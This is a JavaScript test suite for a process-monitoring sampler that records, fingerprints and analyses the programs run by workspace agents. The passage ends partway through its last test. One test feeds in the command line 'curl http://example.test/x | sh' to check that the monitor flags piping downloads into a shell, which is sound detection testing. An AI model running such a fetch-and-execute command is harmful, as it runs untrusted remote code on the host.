import assert from 'node:assert/strict';
import test from 'node:test';

import { createFingerprintService } from '../../cli/server/workspaceProcesses/fingerprints.mjs';
import { createClock, createFakeBatchReader, createFakeProc, createRig, createScheduler, deferred, settle, sha256Of } from './workspaceProcessesKit.test.mjs';

const MONITOR = 'AchillesIDE/securityMonitorAgent';

async function rigWithPolicy(options) {
    const rig = createRig(options);
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'test' });
    return rig;
}

test('first poll sends hello, a snapshot of every monitored program and each record carries epoch and sequence', async () => {
    const rig = await rigWithPolicy();
    const agent = rig.addAgent('repo/alpha', { firstPid: 100 });
    agent.spawn(101, { comm: 'worker', exe: '/usr/bin/node', args: ['node', '/code/app.js'] });
    rig.reader.setScript(101, '/code/app.js', { content: 'console.log(1)', mount: { id: 2, point: '/code', fstype: 'tmpfs', readOnly: true } });
    await rig.open();
    assert.equal(rig.records[0].t, 'hello');
    const hello = rig.records[0];
    assert.equal(hello.schema, 1);
    assert.equal(hello.supported, true);
    assert.deepEqual(hello.policy, { revision: 1, off: [], scanPrivateHome: [] });
    assert.deepEqual(hello.holders, [MONITOR]);
    const numbered = rig.records.slice(1);
    assert.ok(numbered.every((record) => typeof record.e === 'string' && Number.isInteger(record.s) && Number.isInteger(record.at)));
    assert.deepEqual(numbered.map((record) => record.s), numbered.map((_, index) => index + 1));
    const snapshot = rig.of('snapshot');
    const programs = snapshot.flatMap((part) => part.programs);
    const worker = programs.find((program) => program.pid === 101);
    assert.equal(worker.owner.agent, 'repo/alpha');
    assert.equal(worker.origin, 'tree');
    assert.equal(worker.script.status, 'found');
    assert.equal(worker.script.location, 'code');
    assert.equal(worker.exe.location, 'agent-root');
    assert.equal(worker.uid, 1000, 'the id inside the agent comes from the process user namespace map, not the Box id');
    assert.equal(worker.owner.codeWritableByAgents, false);
    assert.equal(rig.of('started').length, 0, 'programs found by the first poll are in the snapshot, not announced one by one');
});

test('A8: a two-second program gets started and exited records and its fingerprint arrives after it has exited', async () => {
    const rig = await rigWithPolicy();
    const agent = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    agent.spawn(200, { comm: 'tool', exe: '/tmp/tool', args: ['/tmp/tool'] });
    rig.reader.setExecutable(200, { content: 'tool-bytes' });
    const gate = deferred();
    rig.reader.state.gate = gate;
    await rig.tick(1000);
    const started = rig.of('started');
    assert.equal(started.length, 1);
    assert.equal(started[0].program.pid, 200);
    assert.ok(started[0].e && started[0].s);
    rig.proc.remove(200);
    await rig.tick(1000);
    const exited = rig.of('exited');
    assert.equal(exited.length, 1);
    assert.deepEqual(exited[0].id, { pid: 200, start: 2000, gen: 1 });
    assert.equal(exited[0].partial, undefined);
    const ownFingerprints = () => rig.of('fingerprint').filter((record) => record.id.pid === 200);
    assert.equal(ownFingerprints().length, 0);
    gate.resolve();
    await settle();
    const fingerprints = ownFingerprints();
    assert.equal(fingerprints.length, 1);
    assert.equal(fingerprints[0].sha256, sha256Of('tool-bytes'));
    assert.equal(fingerprints[0].which, 'exe');
    assert.ok(fingerprints[0].s > exited[0].s, 'the fingerprint follows the exit in the numbered log');
});

test('the injected timers drive one poll per second, and nothing is left armed once the sampler has stopped', async () => {
    const rig = await rigWithPolicy();
    rig.addAgent('repo/alpha', { firstPid: 100 });
    const { subscription } = rig.subscribe();
    await settle();
    assert.equal(rig.inventory.status().completedPolls, 1);
    for (let second = 1; second <= 12; second += 1) await rig.scheduler.advance(1000);
    assert.equal(rig.inventory.status().completedPolls, 13, 'one poll for every second that passed');
    assert.ok(rig.of('usage').length >= 2, 'usage arrives on its own ten-second rhythm');
    assert.equal(rig.scheduler.pending(), 1, 'exactly one poll timer is armed');
    subscription.close();
    assert.equal(rig.scheduler.pending(), 2, 'the poll timer and the grace timer');
    await rig.scheduler.advance(61_000);
    assert.equal(rig.inventory.status().running, false);
    assert.equal(rig.scheduler.pending(), 0, 'no timer survives the stop');
    assert.equal(rig.reader.state.started, 1);
    assert.equal(rig.reader.state.stopped, 1);
});

test('closing the inventory ends the sampler at once and releases every held handle', async () => {
    const rig = await rigWithPolicy();
    rig.addAgent('repo/alpha', { firstPid: 100 }).spawn(101, { comm: 'w', exe: '/usr/bin/w', args: ['w'] });
    await rig.open();
    assert.ok(rig.inventory.sampler.fingerprints.stats().held > 0);
    const sampler = rig.inventory.sampler;
    rig.inventory.close();
    assert.equal(sampler.fingerprints.stats().held, 0);
    assert.equal(rig.scheduler.pending(), 0);
    assert.equal(rig.reader.released.length > 0, true);
    assert.throws(() => rig.inventory.subscribe({ onRecord() {} }), /closed/);
});

// ----- cost and limits -----

import { createReaderGate, MAX_READER_IN_FLIGHT } from '../../cli/server/workspaceProcesses/readerGate.mjs';
import { createTableReader, TABLE_CHUNK } from '../../cli/server/workspaceProcesses/tableReader.mjs';
import { createProcfs } from '../../cli/server/workspaceProcesses/procfs.mjs';


test('cost 2: a command line that stalls blinds only its own owner: its programs are found with unreadable command lines, the stream says so, other owners are read', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    alpha.spawn(101, { comm: 'hostile', exe: '/usr/bin/hostile', args: ['hostile'] });
    beta.spawn(301, { comm: 'honest', exe: '/usr/bin/honest', args: ['honest', 'a'] });
    rig.batch.stall.add(101);
    await rig.open();
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    const hostile = programs.find((program) => program.pid === 101);
    assert.deepEqual([hostile.cmd.unreadable, hostile.owner.agent], [true, 'repo/alpha'], 'discovered and attributed, with an unreadable command line');
    assert.ok(rig.of('fingerprint').some((record) => record.id.pid === 101 && record.sha256), 'and still fingerprinted');
    assert.equal(programs.find((program) => program.pid === 301).cmd.text, 'honest a');
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'repo/alpha'), 'the gap names the owner of the stalled read');
    const asked = () => rig.batch.batches.flat().filter((pid) => pid >= 100 && pid < 200).length;
    const before = asked();
    alpha.spawn(102, { comm: 'hostile', exe: '/usr/bin/hostile', args: ['hostile2'] });
    beta.spawn(302, { comm: 'honest', exe: '/usr/bin/honest', args: ['honest', 'b'] });
    const polls = rig.inventory.status().completedPolls;
    await rig.run(6000);
    assert.equal(rig.inventory.status().completedPolls, polls + 6, 'the one-second rhythm is kept');
    assert.equal(asked(), before, 'no further command line of the blinded owner is asked for');
    const started = (pid) => rig.of('started').map((record) => record.program).find((program) => program.pid === pid);
    assert.equal(started(102).cmd.unreadable, true);
    assert.equal(started(302).cmd.text, 'honest b', 'another owner is read as before');
    assert.equal(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'), false);
});

test('cost 2: past the bound of abandoned threads every command line fails at once and the gap has scope all; reading resumes when the bound is lifted', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(101, { comm: 'job', exe: '/usr/bin/job', args: ['job', 'x'] });
    rig.batch.bound = true;
    await rig.open();
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'));
    assert.equal(rig.of('snapshot').flatMap((part) => part.programs).find((program) => program.pid === 101).cmd.unreadable, true);
    const polls = rig.inventory.status().completedPolls;
    await rig.run(3000);
    assert.equal(rig.inventory.status().completedPolls, polls + 3, 'polls keep their rhythm');
    rig.batch.bound = false;
    await rig.run(7000);
    const reread = rig.of('changed').filter((record) => record.what === 'arguments' && record.program.pid === 101);
    assert.equal(reread.length, 1);
    assert.equal(reread[0].program.cmd.text, 'job x', 'the command line is read at the next five-second check');
});

test('cost 2: the reader and the owners it blinded live as long as the inventory: a new run of the sampler does not start them clean, a new first process of the container does', { timeout: 30_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    alpha.spawn(101, { comm: 'hostile', exe: '/usr/bin/hostile', args: ['hostile'] });
    beta.spawn(301, { comm: 'honest', exe: '/usr/bin/honest', args: ['honest'] });
    rig.batch.stall.add(101);
    const first = await rig.open();
    const asked = () => rig.batch.batches.flat().filter((pid) => pid >= 100 && pid < 200).length;
    const before = asked();
    first.subscription.close();
    await rig.scheduler.advance(61_000);
    assert.equal(rig.inventory.status().running, false, 'the sampler stopped');
    rig.batch.stall.clear();
    const second = rig.subscribe();
    await rig.inventory.poll();
    await rig.run(7000);
    assert.equal(asked(), before, 'the blinded agent is still not read in the new run, though nothing stalls any more');
    const program = rig.of('snapshot').flatMap((part) => part.programs).filter((entry) => entry.pid === 101).at(-1);
    assert.equal(program.cmd.unreadable, true);
    assert.equal(rig.batch.started, 2, 'the reader itself was started again with the new run');
    second.subscription.close();
    // A restarted container has a new first process (and, as far as the core knows, may have the same instance id).
    alpha.spawn(150, { comm: 'init2', exe: '/usr/bin/init2', args: ['init2'] });
    rig.containers[0] = { ...rig.containers[0], firstPid: 150 };
    rig.stamp = 'new-first-process';
    rig.subscribe();
    await rig.run(8000);
    assert.ok(asked() > before, 'a container whose first process is another one starts clean and is read');
});

test('cost 2: the thread of the sampler is started with it and ended with it', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const handle = await rig.open();
    assert.equal(rig.batch.started, 1);
    handle.subscription.close();
    await rig.scheduler.advance(61_000);
    assert.equal(rig.batch.stopped, 1);
});

test('cost 3: a clean start waits for the helper, never exceeds the requests it accepts, and emits no temporary answer or degraded gap', { timeout: 20_000 }, async () => {
    const rig = createRig({ samplerOptions: { detailsDeadlineMs: 800 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    for (let index = 0; index < 300; index += 1) {
        alpha.spawn(2000 + index, { comm: 'job', exe: '/usr/bin/job', args: ['job', String(index)] });
        rig.reader.setExecutable(2000 + index, { inode: 7000 + (index % 10), content: `binary-${index % 10}` });
    }
    rig.reader.state.maxPending = 64;
    rig.reader.state.latency = true;
    rig.reader.state.startGate = deferred();
    rig.subscribe();
    const first = rig.inventory.poll();
    await settle();
    assert.deepEqual(rig.reader.calls, [], 'the first poll waits for the helper to start');
    rig.reader.state.startGate.resolve();
    await first;
    for (let round = 0; round < 40; round += 1) await settle();
    assert.ok(rig.reader.pending.peak <= MAX_READER_IN_FLIGHT, `at most ${MAX_READER_IN_FLIGHT} requests in flight, saw ${rig.reader.pending.peak}`);
    assert.ok(MAX_READER_IN_FLIGHT < 64);
    const temporary = rig.of('fingerprint').filter((record) => record.unavailable && /reader-unavailable|busy|timeout|reader-restarted/.test(record.reason));
    assert.deepEqual(temporary, [], 'no temporary answer reaches the stream');
    assert.deepEqual(rig.of('gap').filter((record) => record.reason === 'degraded'), []);
    const done = new Set(rig.of('fingerprint').filter((record) => record.which === 'exe' && record.sha256).map((record) => record.id.pid));
    for (let index = 0; index < 300; index += 1) assert.ok(done.has(2000 + index), `program ${2000 + index} has its final fingerprint`);
});

test('cost 3: a helper that fails to start does not hold the first poll: it goes on as before and says so', { timeout: 20_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    rig.addAgent('repo/alpha', { firstPid: 100 });
    rig.reader.state.startGate = deferred();
    rig.subscribe();
    const first = rig.inventory.poll();
    await settle();
    rig.reader.state.startGate.reject(new Error('no helper'));
    await first;
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'));
    assert.ok(rig.of('snapshot').flatMap((part) => part.programs).length > 0);
});

test('cost 3: a failure that is tried again is no answer; after the named number of retries it becomes final and the gap is emitted', { timeout: 20_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request, ...rest) => {
        if (request.pid >= 200 && request.pid < 203) throw Object.assign(new Error('busy'), { code: 'reader-unavailable' });
        return original(request, ...rest);
    };
    for (let index = 0; index < 3; index += 1) alpha.spawn(200 + index, { comm: 'job', exe: '/usr/bin/job', args: ['job'] });
    await rig.run(10_000);
    assert.deepEqual(rig.of('fingerprint').filter((record) => record.id.pid >= 200 && record.id.pid < 203), [], 'nothing is emitted while it is still being retried');
    assert.deepEqual(rig.of('gap').filter((record) => record.reason === 'degraded'), []);
    await rig.run(25_000);
    const final = rig.of('fingerprint').filter((record) => record.id.pid >= 200 && record.id.pid < 203);
    assert.equal(final.length, 3, 'one final answer per program');
    assert.ok(final.every((record) => record.unavailable === 'refused' && /still failing after 3 retries/.test(record.reason) && /reader-unavailable/.test(record.reason)));
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'));
    const before = rig.reader.calls.filter((call) => call.startsWith('openExecutable:200')).length;
    await rig.run(12_000);
    assert.equal(rig.reader.calls.filter((call) => call.startsWith('openExecutable:200')).length, before, 'and it is not tried again');
});

test('cost 3: the reader gate keeps requests in flight below the limit, and drops a request nobody wants any more', { timeout: 20_000 }, async () => {
    const gate = createReaderGate({ reader: { openExecutable: () => new Promise((resolve) => setTimeout(() => resolve({}), 1)), release: async () => {} }, limit: 3 });
    let wanted = true;
    const calls = [];
    const open = (index, guard) => gate.openExecutable({ pid: index, owner: `owner-${index}` }, guard).then(() => calls.push(index), (error) => calls.push(error.code));
    const all = [open(1), open(2), open(3), open(4), open(5, () => wanted), open(6)];
    assert.deepEqual(gate.stats(), { active: 3, queued: 3, peak: 3 });
    wanted = false;
    await Promise.all(all);
    assert.ok(calls.includes('cancelled'), 'a request whose guard says no is not sent');
    assert.equal(gate.stats().peak, 3);
});

test('cost 1: the table is read in chunks with a turn of the event loop between them, and an unchanged status line gives the same entry', { timeout: 20_000 }, async () => {
    assert.equal(TABLE_CHUNK, 128);
    const proc = createFakeProc();
    for (let pid = 2; pid < 1002; pid += 1) proc.add(pid, { ppid: 1 });
    const procfs = createProcfs({ fs: proc.fs });
    const tables = createTableReader({ procfs });
    let turns = 0;
    let building = true;
    const ticker = () => { if (!building) return; turns += 1; setImmediate(ticker); };
    setImmediate(ticker);
    const first = await tables.buildTable(procfs.listPids());
    building = false;
    assert.ok(turns >= Math.floor(1000 / TABLE_CHUNK), `the loop got ${turns} turns during a 1,000 process table`);
    const second = await tables.buildTable(procfs.listPids());
    assert.equal(second.get(500), first.get(500), 'byte-identical status line: the same entry, no new garbage');
    proc.update(500, { utime: 5 });
    const third = await tables.buildTable(procfs.listPids());
    assert.notEqual(third.get(500), second.get(500));
    assert.equal(third.get(501), second.get(501));
});

test('cost 4: unchanged programs use one table read plus bounded identity checks for due work, and one command-line batch', async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100, conmonPid: 9000 });
    for (let index = 0; index < 100; index += 1) alpha.spawn(1100 + index, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady', String(index)] });
    await rig.open();
    await rig.run(7000);
    const pids = rig.proc.pids();
    const total = pids.length;
    const classSizes = new Set([0, 1, 2, 3, 4].map((residue) => pids.filter((pid) => pid % 5 === residue).length));
    let commandLines = 0;
    for (let poll = 0; poll < 5; poll += 1) {
        rig.proc.resetOps();
        const batchesBefore = rig.batch.batches.length;
        await rig.tick(1000);
        const { syncBy, asyncBy } = rig.proc.ops;
        assert.equal(syncBy.list, 1);
        assert.equal(syncBy['ns/pid'] || 0, 0, 'no namespace read for a program whose identity did not change');
        assert.equal((syncBy.status || 0) + (syncBy.uid_map || 0), 0, 'no user id read');
        assert.deepEqual(asyncBy, {}, 'no asynchronous file operation on the main thread at all');
        const sent = rig.batch.batches.slice(batchesBefore);
        assert.ok(sent.length <= 1, `at most one batch message, saw ${sent.length}`);
        const due = sent.flat().length;
        assert.equal(syncBy.stat, total + due, 'one table read per process and one post-read identity guard per due deep check');
        assert.ok(classSizes.has(due), `${due} command lines are due in this poll, a fifth of the programs`);
        assert.equal(syncBy.exe || 0, due, 'the executable link is read exactly with its command line');
        assert.equal(syncBy.owner || 0, due, 'one status call of the process directory notices a changed user id, only for the programs that are due');
        commandLines += due;
    }
    assert.equal(commandLines, total, 'every program is checked once in five polls');
});

test('poll 2: an owner whose reader answers take 10 s holds up nobody: 15 polls keep the one-second rhythm, no overrun gap, another owner\'s start, change and exit arrive on time, and the slow owner\'s results are applied when they come', { timeout: 40_000 }, async () => {
    const rig = await rigWithPolicy();
    const slow = rig.addAgent('repo/slow', { firstPid: 100 });
    const honest = rig.addAgent('repo/honest', { firstPid: 300 });
    slow.spawn(101, { comm: 'job', exe: '/usr/bin/job', args: ['job'] });
    honest.spawn(301, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
    await rig.open();
    await rig.run(6000);
    assert.ok(rig.of('snapshot').some((part) => part.programs.some((program) => program.pid === 101)), 'the slow owner\'s first program is known');
    // From now on every answer of the reader for the slow owner takes ten seconds.
    const hold = deferred();
    rig.reader.state.hold = new Map([['repo/slow', hold.promise]]);
    const tick = async () => {
        rig.clock.advance(1000);
        const done = await Promise.race([rig.inventory.poll().then(() => true), new Promise((resolve) => { setTimeout(() => resolve(false), 3000); })]);
        assert.equal(done, true, 'the poll came back although the reader of one owner does not answer');
        await settle();
    };
    const polls = rig.inventory.status().completedPolls;
    const at = {};
    rig.proc.update(101, { exe: '/usr/bin/job (deleted)' }); // a deleted-check that needs the reader
    for (let index = 0; index < 15; index += 1) {
        if (index === 1) slow.spawn(150, { comm: 'late', exe: '/usr/bin/late', args: ['late'] });
        if (index === 2) honest.spawn(302, { comm: 'fresh', exe: '/usr/bin/fresh', args: ['fresh'] });
        if (index === 3) rig.proc.update(302, { exe: '/usr/bin/fresh2' });
        if (index === 9) rig.proc.remove(302);
        await tick();
        if (index === 2) at.started = rig.of('started').some((record) => record.program.pid === 302);
    }
    assert.equal(rig.inventory.status().completedPolls, polls + 15, 'every poll completed');
    assert.equal(rig.of('gap').some((record) => record.reason === 'overrun'), false, 'no overrun gap');
    assert.equal(at.started, true, 'the start of the honest owner\'s program was announced in the poll that saw it');
    assert.ok(rig.of('changed').some((record) => record.id.pid === 302 && record.what === 'executable'), 'its change was reported within the five-second check');
    assert.ok(rig.of('exited').some((record) => record.id.pid === 302), 'its exit was reported');
    assert.equal(rig.of('started').some((record) => record.program.pid === 150), false, 'the slow owner\'s new program waits for its reader');
    hold.resolve();
    rig.reader.state.hold = null;
    await rig.run(6000);
    assert.ok(rig.of('started').some((record) => record.program.pid === 150), 'and is announced when the reader answers');
    assert.ok(rig.of('changed').some((record) => record.id.pid === 101 && record.what === 'executable'), 'the deleted-check result of the slow owner is applied when it comes');
});

test('cost 4: the five-second check asks for a digest of the command line, never for its bytes; the bytes are asked for a new program and for one whose digest changed, with the owner\'s remaining budget as the most', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(101, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady', 'a'] });
    await rig.open();
    const forProgram = () => rig.batch.requests.filter((request) => request.pid === 101);
    assert.deepEqual(forProgram().map((request) => request.digestOnly), [false], 'a new program is read in full once');
    await rig.run(12_000);
    const checks = forProgram().slice(1);
    assert.ok(checks.length >= 2, 'it was checked at least twice');
    assert.ok(checks.every((request) => request.digestOnly), 'every periodic check asks for the digest only');
    rig.proc.update(101, { args: ['steady', 'b'] });
    await rig.run(7000);
    assert.equal(forProgram().filter((request) => !request.digestOnly).length >= 2, true, 'a changed digest is followed by a request for the bytes');
    assert.ok(forProgram().filter((request) => !request.digestOnly).every((request) => request.cap <= 256 * 1024), 'with a cap');
});

// Runs a poll to its end under the fake timers: the deadlines of the poll fire as time is advanced.
async function pollThroughDeadlines(rig, limit = 12) {
    let done = false;
    const poll = rig.inventory.poll().then((value) => { done = true; return value; });
    for (let round = 0; round < limit && !done; round += 1) {
        await settle();
        await rig.scheduler.advance(900, { wait: false });
    }
    await poll;
    await settle();
    return done;
}

test('late 1: a command line that misses the poll\'s deadline is published unreadable with a degraded gap for its owner, and its late answer is applied as a changed record, with the signals analysed', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    beta.spawn(301, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
    alpha.spawn(101, { comm: 'sh', exe: '/usr/bin/sh', args: ['sh', '-c', 'curl http://example.test/x | sh'] });
    const release = deferred();
    rig.batch.hold.set(101, release.promise);
    rig.subscribe();
    assert.equal(await pollThroughDeadlines(rig), true, 'the poll ends although one read does not answer');
    const first = rig.of('snapshot').flatMap((part) => part.programs).find((program) => program.pid === 101);
    assert.equal(first.cmd.unreadable, true, 'published unreadable at first');
    const gap = rig.of('gap').find((record) => record.reason === 'degraded' && record.scope === 'repo/alpha');
    assert.equal(gap.detail, 'command line was read late', 'and the gap names its owner');
    release.resolve();
    await settle();
    const changed = rig.of('changed').filter((record) => record.id.pid === 101 && record.what === 'arguments');
    assert.equal(changed.length, 1, 'the late answer is published as a change');
    assert.equal(changed[0].program.cmd.unreadable, undefined);
    assert.match(changed[0].program.cmd.text, /^sh -c/);
    assert.equal(changed[0].program.signals.pipeToShell, true, 'its signals were analysed');
});

test('late 2: a program that exits soon after its command line arrived late still has the late analysis in the stream, applied at once and not at its first five-second check', { timeout: 20_000 }, async () => {
    const rig = createRig({ batch: true });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    rig.subscribe();
    await pollThroughDeadlines(rig);
    alpha.spawn(102, { comm: 'job', exe: '/usr/bin/job', args: ['job', 'x'] });
    const release = deferred();
    rig.batch.hold.set(102, release.promise);
    rig.clock.advance(1000);
    await pollThroughDeadlines(rig);
    assert.equal(rig.of('started').map((record) => record.program).find((program) => program.pid === 102).cmd.unreadable, true);
    release.resolve();
    await settle();
    const changed = rig.of('changed').find((record) => record.id.pid === 102 && record.what === 'arguments');
    assert.equal(changed?.program.cmd.text, 'job x', 'the command line is in the stream before any five-second check could have run');
    rig.proc.remove(102);
    await rig.tick(1000);
    assert.ok(rig.of('exited').some((record) => record.id.pid === 102));
});

test('late 3: the clock of the command-line wait starts when the reads are issued, not at the start of the poll, and the last-Reinstall lookups of a poll share one deadline', { timeout: 20_000 }, async () => {
    let lookups = 0;
    const rig = createRig({ batch: true, deps: { lastReinstall: () => { lookups += 1; return new Promise(() => {}); } } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    for (let index = 0; index < 5; index += 1) {
        const agent = rig.addAgent(`repo/agent${index}`, { firstPid: 100 + index * 100 });
        agent.spawn(101 + index * 100, { comm: 'job', exe: '/usr/bin/job', args: ['job', String(index)] });
    }
    rig.subscribe();
    let done = false;
    const poll = rig.inventory.poll().then(() => { done = true; });
    await settle();
    await rig.scheduler.advance(2100, { wait: false });
    await settle();
    await rig.scheduler.advance(900, { wait: false });
    await settle();
    assert.equal(done, true, 'one deadline for all five lookups: the poll ends after it');
    await poll;
    assert.equal(lookups, 1, 'no further lookup is asked after the deadline');
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    assert.ok(programs.filter((program) => program.pid > 100 && program.pid % 100 === 1).every((program) => program.cmd.unreadable !== true), 'the command lines were read although the lookups were slow');
});

test('late 4: a container list that takes longer than the command-line wait does not use it up: the clock starts when the command lines are asked for', { timeout: 20_000 }, async () => {
    const gate = deferred();
    let rigRef;
    const rig = createRig({ batch: true, deps: { listContainers: async () => { await gate.promise; return rigRef.containers.map((container) => ({ ...container })); } } });
    rigRef = rig;
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(101, { comm: 'job', exe: '/usr/bin/job', args: ['job', 'quick'] });
    rig.subscribe();
    let done = false;
    const poll = rig.inventory.poll().then(() => { done = true; });
    await settle();
    await rig.scheduler.advance(700, { wait: false }); // the list is slow: more than the 500 ms of the command-line wait
    gate.resolve();
    for (let round = 0; round < 8 && !done; round += 1) {
        await settle();
        await rig.scheduler.advance(900, { wait: false });
    }
    await poll;
    const program = rig.of('snapshot').flatMap((part) => part.programs).find((entry) => entry.pid === 101);
    assert.equal(program.cmd.text, 'job quick', 'the command line was read');
    assert.equal(program.cmd.unreadable, undefined);
    assert.equal(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'repo/alpha'), false);
});

test('stopping an inventory clears its sampler data and late discovery cannot repopulate it', async () => {
    const gate = deferred();
    const rig = await rigWithPolicy({ deps: { listContainers: () => gate.promise } });
    rig.addAgent('repo/alpha', { firstPid: 100 });
    const { subscription } = rig.subscribe();
    await settle();
    const old = rig.inventory.sampler;
    rig.inventory.close();
    assert.equal(rig.inventory.sampler, null);
    assert.equal(old.log.size, 0);
    assert.equal(old.liveProgramCount(), 0);
    gate.resolve([]);
    await settle();
    assert.equal(old.log.size, 0);
    assert.equal(old.liveProgramCount(), 0);
    subscription.close();
});

test('Slice 1: sampler retires exact readerLabel on switch-off, container replacement, container exit, and mountRevision change', async () => {
    const rig = await rigWithPolicy();
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 200 });
    alpha.spawn(101, { comm: 'a', exe: '/usr/bin/a', args: ['a'] });
    beta.spawn(201, { comm: 'b', exe: '/usr/bin/b', args: ['b'] });
    await rig.open();
    assert.deepEqual(rig.reader.retiredOwners, []);

    // (a) monitoring-off triggers retireOwner for exact readerLabel of switched-off agent
    rig.inventory.setPolicy({ revision: 2, off: ['repo/alpha'] }, { setBy: 'admin' });
    await rig.tick(1000);
    assert.deepEqual(rig.reader.retiredOwners, ['repo/alpha#100:1000']);
    rig.reader.retiredOwners.length = 0;

    // (b) mountRevision change retires exact readerLabel of affected container
    rig.containers.find((c) => c.agent === 'repo/beta').mountRevision = 2;
    rig.stamp = 'rev-2';
    await rig.tick(1000);
    assert.deepEqual(rig.reader.retiredOwners, ['repo/beta#200:2000']);
    rig.reader.retiredOwners.length = 0;

    // (c) container replacement (new firstPid/start) retires previous exact readerLabel
    rig.proc.remove(201);
    rig.proc.remove(200);
    rig.proc.remove(beta.conmonPid);
    const betaIndex = rig.containers.findIndex((c) => c.agent === 'repo/beta');
    rig.containers.splice(betaIndex, 1);
    const beta2 = rig.addAgent('repo/beta', { firstPid: 300 });
    beta2.spawn(301, { comm: 'b', exe: '/usr/bin/b', args: ['b'] });
    await rig.tick(1000);
    assert.deepEqual(rig.reader.retiredOwners, ['repo/beta#200:2000']);
    rig.reader.retiredOwners.length = 0;

    // (d) container exit retires exact readerLabel
    rig.proc.remove(301);
    rig.proc.remove(300);
    await rig.tick(1000);
    assert.deepEqual(rig.reader.retiredOwners, ['repo/beta#300:3000']);
});

test('Slice 2 (S2-4): deepCheck skips redundant pre-read stat when preVerified while keeping reuse guards and keeping link-change guard', async () => {
    const statCalls = [];
    const rig = await rigWithPolicy({
        deps: { onProcRead: (kind, pid) => { if (kind === 'stat') statCalls.push(pid); } },
    });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(105, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '1'] });
    await rig.open();
    // Advance past deepIntervalMs (5000ms) with a known live PID 105
    statCalls.length = 0;
    for (let i = 0; i < 5; i += 1) await rig.tick(1000);
    // Count stats across 5 ticks of unchanged pid 100 + 105:
    // Each tick builds table once (2 stats) and only ONE 5s deepCheck runs for 100 and 105:
    // pre-Slice2 ran 4 stats per deepCheck PID (8 extra stats/5s = 18 total); Slice 2 runs 1 per deepCheck PID (12 total).
    assert.ok(statCalls.filter((p) => p === 105).length <= 6, `expected <= 6 stats (5 table + 1 post-read guard) for pid 105, got ${statCalls.filter((p) => p === 105).length}`);

    // Now simulate pid reuse during readDirectDetails inside deepCheck: startStack mutates mid-read -> must reject!
    const { readDirectDetails } = await import('../../cli/server/workspaceProcesses/programState.mjs');
    const procfsMut = {
        readStat(pid) { return { pid, ppid: 100, start: 1000, startStack: pid === 105 ? '9999' : '1' }; },
        async readCmdlineDigest() { return { digest: 'd1', overLimit: false }; },
        async readExeLink() { return '/usr/bin/sleep'; },
        readOwnerId() { return 0; },
        async readUid() { return 0; },
    };
    const rejected = await readDirectDetails(procfsMut, 105, {
        identity: { pid: 105, start: 1000, startStack: '281474000000000' },
        analyze: false,
        preVerified: true,
    });
    assert.equal(rejected, null, 'post-read sameProcess guard must still reject mutated identity even with preVerified: true');
});

test('Slice 2 (S2-3): release-on-hit sends zero release RPCs on churn and still resolves exited process file bytes', async () => {
    const rig = await rigWithPolicy();
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const origOpen = rig.reader.openExecutable;
    const seenByOwner = new Map();
    const releaseManyCalls = [];
    rig.reader.releaseMany = async (handles) => {
        releaseManyCalls.push([...handles]);
        for (const h of handles) rig.reader.released.push(h);
    };
